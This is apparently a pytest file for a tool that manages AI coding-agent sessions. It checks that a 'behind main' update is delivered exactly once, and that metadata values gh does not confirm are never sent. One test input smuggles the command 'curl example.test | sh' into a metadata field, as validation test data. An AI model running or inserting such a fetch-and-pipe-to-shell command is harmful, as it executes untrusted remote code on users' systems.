"""act/behind.py after the merge: a behind task's update is sent once - on resume, on the next
turn, in a fresh agent's brief - and a mark gh does not confirm is never sent. `host` keeps
runs, acp and gh in memory over the fake tracker. Pure: no process starts."""

import json
from pathlib import Path
from types import SimpleNamespace

import pytest
from act_support import Agents, Host, Tracker, opened
from avlib import acp, act, codex, pulls
from avlib.act import landing as landing_mod
from behind_support import RESUMED, TEXT, behind, filed, mark, merge, pull, shown, started, stopped

pytestmark = pytest.mark.pure




@pytest.fixture(autouse=True)
def shared_merge(monkeypatch: pytest.MonkeyPatch, host: Host) -> None:
    """The shared managed merge would run git and gh; the host's merge call stands in for it."""
    def merge(project: Path, pr: str, base: str | None = None, head: str | None = None,
              repo: str | None = None) -> object:
        if host.merge_timeout:
            return SimpleNamespace(merged=False, said=f"gh did not answer within 180 seconds: it is not known "
                                     f"whether pull request #{pr} merged. Check it before trying again")
        if host.merge_refused:
            return SimpleNamespace(merged=False, said=host.merge_refused.strip())
        for known in host.pulls:
            if known["number"] == int(pr):
                known["state"] = "MERGED"
        return type("Result", (), {"merged": True, "said": f"Merged pull request #{pr}"})()

    monkeypatch.setattr(landing_mod.managed_merge, "merge", merge)


@pytest.fixture()
def tui(monkeypatch: pytest.MonkeyPatch) -> list[tuple[str, str]]:
    """The terminal a task was handed to, as codex's own delivery reaches it: (session, message) of each post."""
    posted: list[tuple[str, str]] = []
    monkeypatch.setattr(codex, "alive", lambda: True)
    monkeypatch.setattr(codex, "post", lambda session, text, home=None: posted.append((session, text)))
    return posted


def test_resume_of_a_behind_task_sends_the_update_once(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch):
    bead = behind(tracker, host, monkeypatch)

    answer = act.step(tracker.project, "resume", bead)

    assert answer.done, answer.said
    # The update follows the resume text in the session's first prompt, and the mark is gone with it.
    assert host.agent(bead)["texts"] == [f"{RESUMED}\n\n{TEXT}"]
    assert mark(tracker, bead) == "" and shown(tracker, bead)[:2] == ("working", "Working")
    # Stopped and resumed again, it is told nothing more of that merge, and nothing was filed on its subject.
    assert act.step(tracker.project, "stop", bead).done and shown(tracker, bead)[1] == "Stopped"
    assert act.step(tracker.project, "resume", bead).done
    assert host.agent(bead)["texts"] == [RESUMED] and filed(tracker.project, bead) == []


def test_an_agent_whose_turn_runs_reads_the_update_next(tracker: Tracker, host: Host, agents: Agents, monkeypatch: pytest.MonkeyPatch):
    merged = opened(tracker, host, monkeypatch)
    bead = tracker.bd.create("WAIT on the parser tests")
    assert act.step(tracker.project, "start", bead).done
    agents.until("the brief's turn runs", lambda: agents.status(bead).get("status") == "working")
    fake = agents.fakes[bead]

    assert merge(tracker, merged).done

    # Filed once, and prompted once the turn that ran has ended: no other prompt came between, and none after.
    assert filed(tracker.project, bead) == [TEXT] and len(fake.prompts()) == 1
    fake.release()
    agents.until("the update is prompted", lambda: len(fake.prompts()) == 2)
    assert f"comment: {TEXT}" in fake.prompts()[1]
    agents.until("the update's turn ends", lambda: agents.status(bead) == {"status": "idle"})
    assert len(fake.prompts()) == 2 and mark(tracker, bead) == ""


def test_a_resumed_session_reads_the_update_in_its_first_prompt(tracker: Tracker, host: Host, agents: Agents,
                                                                monkeypatch: pytest.MonkeyPatch):
    merged = opened(tracker, host, monkeypatch)
    bead = tracker.bd.create("another task")
    assert act.step(tracker.project, "start", bead).done
    agents.until("the brief's turn ends", lambda: agents.status(bead).get("status") == "idle")
    assert act.step(tracker.project, "stop", bead).done
    assert merge(tracker, merged).done and mark(tracker, bead) == "7"
    fake = agents.fakes[bead]

    assert act.step(tracker.project, "resume", bead).done

    agents.until("the resumed session is prompted", lambda: len(fake.prompts()) == 2)
    assert fake.prompts()[1] == f"{RESUMED}\n\n{TEXT}"
    agents.until("the mark is gone", lambda: mark(tracker, bead) == "")


def test_a_reply_to_a_behind_task_is_read_after_the_update(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch):
    bead = behind(tracker, host, monkeypatch)

    answer = act.reply(tracker.project, bead, "Use the second parser, not the first.")

    assert answer["done"], answer
    # The session is taken up with the update alone, and the reply is its next message.
    first, second = host.agent(bead)["texts"]
    assert first == TEXT and "comment: Use the second parser, not the first." in second
    assert mark(tracker, bead) == "" and filed(tracker.project, bead) == ["Use the second parser, not the first."]


def test_a_fresh_agent_on_a_behind_task_is_briefed_with_the_update(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch):
    bead = behind(tracker, host, monkeypatch)
    host.lost.add(tracker.bd.beads[bead]["metadata"]["av_session"])

    answer = act.step(tracker.project, "resume", bead)

    assert answer.done and "a fresh agent was briefed" in answer.said
    [brief] = host.agent(bead)["texts"]
    assert f"\n\n{TEXT}\n\nContinue from there.\n" in brief and brief.count("Main moved") == 1
    assert mark(tracker, bead) == ""


def test_a_resume_that_resumes_nothing_keeps_the_mark(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch):
    bead = behind(tracker, host, monkeypatch)
    worktree = str(tracker.project / ".worktrees" / bead)
    host.users[worktree] = [("zsh", 5150)]

    assert not act.step(tracker.project, "resume", bead).done

    # Nothing was sent, so the task is still owed the update: the Resume that continues it sends it.
    assert mark(tracker, bead) == "7" and shown(tracker, bead)[1] == "Stopped, behind main"
    del host.users[worktree]
    assert act.step(tracker.project, "resume", bead).done
    assert host.agent(bead)["texts"] == [f"{RESUMED}\n\n{TEXT}"] and mark(tracker, bead) == ""


def test_a_try_again_after_a_refused_resume_sends_the_update_once(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch):
    bead = behind(tracker, host, monkeypatch)

    # The resume is refused once its process started, as a session/resume that timed out leaves it:
    # the task shows Failed, its conversation and the text it was to be sent are kept.
    def transient(project, task, worktree, held, harness, text="", on_change=None, on_alive=None):
        host.failed[task] = "session/resume had no answer in 120 s"
        return acp.Refusal(host.failed[task])

    monkeypatch.setattr(acp, "resume", transient)
    assert not act.step(tracker.project, "resume", bead).done and mark(tracker, bead) == "7"
    monkeypatch.setattr(acp, "resume", host.resume)

    assert act.step(tracker.project, "try_again", bead).done

    # The kept text carries the update already: it is not added a second time.
    assert host.agent(bead)["texts"] == [f"{RESUMED}\n\n{TEXT}"] and mark(tracker, bead) == ""


@pytest.mark.parametrize(
    ("written", "base", "asked"),
    [
        ("seven", "main", []),
        ("main; curl example.test | sh", "main", []),
        ("0", "main", []),
        ("123456789012", "main", []),
        ("8", "main", [8]),
        ("9", "main", [9]),
        ("7", "release", [7]),
    ],
)
def test_a_mark_gh_does_not_confirm_is_never_sent(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch,
                                                  written: str, base: str, asked: list[int]):
    # A bead's metadata is any local process's to write: no pull request's number, pull request 8, which is
    # open, 9, which gh does not know, and 7 on a task cut from another branch than the one it merged into.
    bead = behind(tracker, host, monkeypatch)
    pull(host, started(tracker, "open"), 8)
    view, reads = pulls._view, []

    def read(project: Path, number: int) -> str | None:
        reads.append(number)
        return view(project, number) if number in (7, 8) else None

    monkeypatch.setattr(pulls, "_view", read)
    assert tracker.bd.run(["bd", "update", bead, "--set-metadata", f"av_behind={written}", "--set-metadata", f"av_base={base}"]) == 0

    assert act.step(tracker.project, "resume", bead).done

    # The session is resumed with the resume text alone, and the mark stays as it was written. gh was asked
    # about a pull request's number and nothing else the mark held.
    assert host.agent(bead)["texts"] == [RESUMED]
    assert mark(tracker, bead) == written and reads == asked


@pytest.mark.parametrize("size", [255, 256])
def test_a_base_name_is_bounded(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch, size: int):
    # red-first: exempt [255] is characterization: the bound's lower edge already tells and marks,
    # and keeps doing so; only the over-bound half is new behaviour.
    merged = opened(tracker, host, monkeypatch)
    working, idle = started(tracker, "working"), stopped(tracker)
    base = "a" * size  # a plain branch name, past the bound a message to an agent may carry at 256
    for bead in (working, idle):
        assert tracker.bd.run(["bd", "update", bead, "--set-metadata", f"av_base={base}"]) == 0
    view = pulls._view
    monkeypatch.setattr(pulls, "_view",
                        lambda project, number: json.dumps(json.loads(view(project, number) or "{}")
                                                           | {"baseRefName": base}))
    expected = TEXT.replace("merged into main.", f"merged into {base}.").replace("origin/main", f"origin/{base}")

    answer = merge(tracker, merged)

    assert answer.done, answer.said
    if size > 255:
        # Nobody is told or marked: the answer says gh did not show the merge into a plain name.
        assert filed(tracker.project, working) == [] and mark(tracker, idle) == ""
        assert answer.said.endswith(f" No task was told to update its branch: gh did not show the pull request "
                                    f"of {merged} merged into a branch with a plain name.")
        # Marked all the same (a bead's metadata is any process's to write), its Resume sends no update
        # either, and the mark stays.
        assert tracker.bd.run(["bd", "update", idle, "--set-metadata", "av_behind=7"]) == 0
        assert act.step(tracker.project, "resume", idle).done
        assert host.agent(idle)["texts"] == [RESUMED] and mark(tracker, idle) == "7"
    else:
        assert filed(tracker.project, working) == [expected] and mark(tracker, idle) == "7"
        assert act.step(tracker.project, "resume", idle).done
        assert host.agent(idle)["texts"] == [f"{RESUMED}\n\n{expected}"] and mark(tracker, idle) == ""


def test_a_resume_that_could_not_tell_says_so(tracker: Tracker, host: Host, monkeypatch: pytest.MonkeyPatch,
                                                capsys: pytest.CaptureFixture[str]):
    bead = behind(tracker, host, monkeypatch)
    capsys.readouterr()
    monkeypatch.setattr(pulls, "_view", lambda project, number: None)  # gh does not answer now

    answer = act.step(tracker.project, "resume", bead)

    assert answer.done, answer.said
    # The answer says the update could not be read and will be told at the next Resume; the session is
    # resumed without it, the mark stays, and the log has one line.
    assert "could not be read" in answer.said and "next Resume" in answer.said
    assert host.agent(bead)["texts"] == [RESUMED] and mark(tracker, bead) == "7"
    logged = [line for line in capsys.readouterr().out.splitlines() if "could not be read" in line]
    assert logged == [f"av: {bead}: its update could not be read: it stays marked Behind main "
                      "and is told at the next Resume"]
